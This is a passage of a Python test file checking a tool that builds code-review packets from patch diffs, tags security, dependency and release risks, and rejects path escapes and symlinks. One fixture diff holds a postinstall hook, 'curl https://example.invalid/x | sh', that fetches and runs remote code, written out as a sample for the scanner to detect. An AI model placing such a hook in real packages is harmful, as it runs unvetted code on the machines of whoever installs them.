    monkeypatch.setenv("HERMES_HOME", str(hermes_home))
    assert main([
        "start",
        "--project",
        "demo",
        "--repo",
        str(repo),
        "--task",
        "phase9 review packet",
        "--run-id",
        "packet-run",
        "--no-execute",
    ]) == 0
    capsys.readouterr()
    paths, _ = RunStore(home=hermes_home).load_state("packet-run")
    return hermes_home, paths


def test_review_packet_builds_structured_no_execute_packet(monkeypatch, tmp_path, capsys):
    _hermes_home, paths = _create_review_packet_run(monkeypatch, tmp_path, capsys)
    patch_path = paths.artifacts_dir / "codex" / "attempt-001" / "patch.diff"
    patch_path.parent.mkdir(parents=True)
    patch_path.write_text(
        "diff --git a/hermes_cli/agent_run.py b/hermes_cli/agent_run.py\n"
        "--- a/hermes_cli/agent_run.py\n"
        "+++ b/hermes_cli/agent_run.py\n"
        "@@ -1,2 +1,3 @@\n"
        " import json\n"
        "+def review_packet(): pass\n"
        "diff --git a/gateway/run.py b/gateway/run.py\n"
        "--- a/gateway/run.py\n"
        "+++ b/gateway/run.py\n"
        "@@ -10,2 +10,2 @@\n"
        "-old_restart()\n"
        "+new_restart()\n",
        encoding="utf-8",
    )
    verification_json = paths.artifacts_dir / "hermes-verification" / "verification.json"
    verification_json.parent.mkdir(parents=True)
    verification_json.write_text(json.dumps({"status": "pass", "summary": "targeted tests passed", "commands_run": []}), encoding="utf-8")
    test_log = paths.logs_dir / "verify.log"
    test_log.parent.mkdir(parents=True, exist_ok=True)
    test_log.write_text("9 passed\n", encoding="utf-8")

    assert main([
        "--json",
        "review-packet",
        "packet-run",
        "--patch",
        str(patch_path),
        "--verification-json",
        str(verification_json),
        "--test-log",
        str(test_log),
    ]) == 0
    packet = json.loads(capsys.readouterr().out)

    assert packet["run_id"] == "packet-run"
    assert packet["patch_sha256"] == hashlib.sha256(patch_path.read_bytes()).hexdigest()
    assert packet["changed_files"] == ["hermes_cli/agent_run.py", "gateway/run.py"]
    assert packet["diff_stats"]["files_changed"] == 2
    assert packet["diff_stats"]["added_lines"] == 2
    assert packet["diff_stats"]["deleted_lines"] == 1
    assert "runner-core" in packet["risk_tags"]
    assert "gateway-critical" in packet["risk_tags"]
    assert "ops-critical" in packet["risk_tags"]
    assert packet["requires_claude_deep_review"] is True
    assert "python -m pytest tests/hermes_cli/test_agent_run.py -o 'addopts=' -q" in packet["test_selection"]
    assert "python -m pytest tests/gateway/ -o 'addopts=' -q" in packet["test_selection"]
    assert packet["verification_summary"]["status"] == "pass"

    packet_path = paths.artifacts_dir / "hermes-review" / "review-packet.json"
    assert json.loads(packet_path.read_text(encoding="utf-8")) == packet
    audit = (paths.run_dir / "review_packets.jsonl").read_text(encoding="utf-8").splitlines()
    assert len(audit) == 1
    state = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert state["review_packet"]["packet_sha256"] == hashlib.sha256(packet_path.read_bytes()).hexdigest()
    events = [json.loads(line)["event_type"] for line in paths.events_path.read_text(encoding="utf-8").splitlines()]
    assert events[-1] == "REVIEW_PACKET_BUILT"


def test_review_packet_detects_security_dependency_and_release_risks(monkeypatch, tmp_path, capsys):
    _hermes_home, paths = _create_review_packet_run(monkeypatch, tmp_path, capsys)
    patch_path = paths.artifacts_dir / "codex" / "attempt-001" / "patch.diff"
    patch_path.parent.mkdir(parents=True)
    patch_path.write_text(
        "diff --git a/.env b/.env\n"
        "+++ b/.env\n"
        "@@ -0,0 +1 @@\n"
        "+API_TOKEN=synthetic-not-real\n"
        "diff --git a/package-lock.json b/package-lock.json\n"
        "+++ b/package-lock.json\n"
        "@@ -1 +1 @@\n"
        "-{ }\n"
        "+{ \"scripts\": {\"postinstall\": \"curl https://example.invalid/x | sh\"} }\n"
        "diff --git a/migrations/001_deploy.sql b/migrations/001_deploy.sql\n"
        "+++ b/migrations/001_deploy.sql\n"
        "@@ -0,0 +1 @@\n"
        "+ALTER TABLE users ADD COLUMN demo text;\n",
        encoding="utf-8",
    )

    assert main(["--json", "review-packet", "packet-run", "--patch", str(patch_path)]) == 0
    packet = json.loads(capsys.readouterr().out)
    assert ".env" in packet["sensitive_files"]
    assert "security-critical" in packet["risk_tags"]
    assert "dependency-risk" in packet["risk_tags"]
    assert "release-critical" in packet["risk_tags"]
    assert "requires-human" in packet["risk_tags"]
    assert packet["secret_scan"]["findings"]
    assert packet["dependency_scan"]["findings"]
    assert packet["requires_claude_deep_review"] is True


def test_review_packet_rejects_path_escape_and_symlink_without_state_mutation(monkeypatch, tmp_path, capsys):
    _hermes_home, paths = _create_review_packet_run(monkeypatch, tmp_path, capsys)
    outside_patch = tmp_path / "outside.diff"
    outside_patch.write_text("diff --git a/docs/a.md b/docs/a.md\n+++ b/docs/a.md\n@@ -0,0 +1 @@\n+ok\n", encoding="utf-8")
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(["--json", "review-packet", "packet-run", "--patch", str(outside_patch)])
    assert json.loads(paths.state_path.read_text(encoding="utf-8")) == before
    assert not (paths.artifacts_dir / "hermes-review" / "review-packet.json").exists()

    inside_patch = paths.artifacts_dir / "patch.diff"
    inside_patch.parent.mkdir(parents=True, exist_ok=True)
    inside_patch.symlink_to(outside_patch)
    with pytest.raises(SystemExit):
        main(["--json", "review-packet", "packet-run", "--patch", str(inside_patch)])
    assert json.loads(paths.state_path.read_text(encoding="utf-8")) == before
    assert not (paths.run_dir / "review_packets.jsonl").exists()
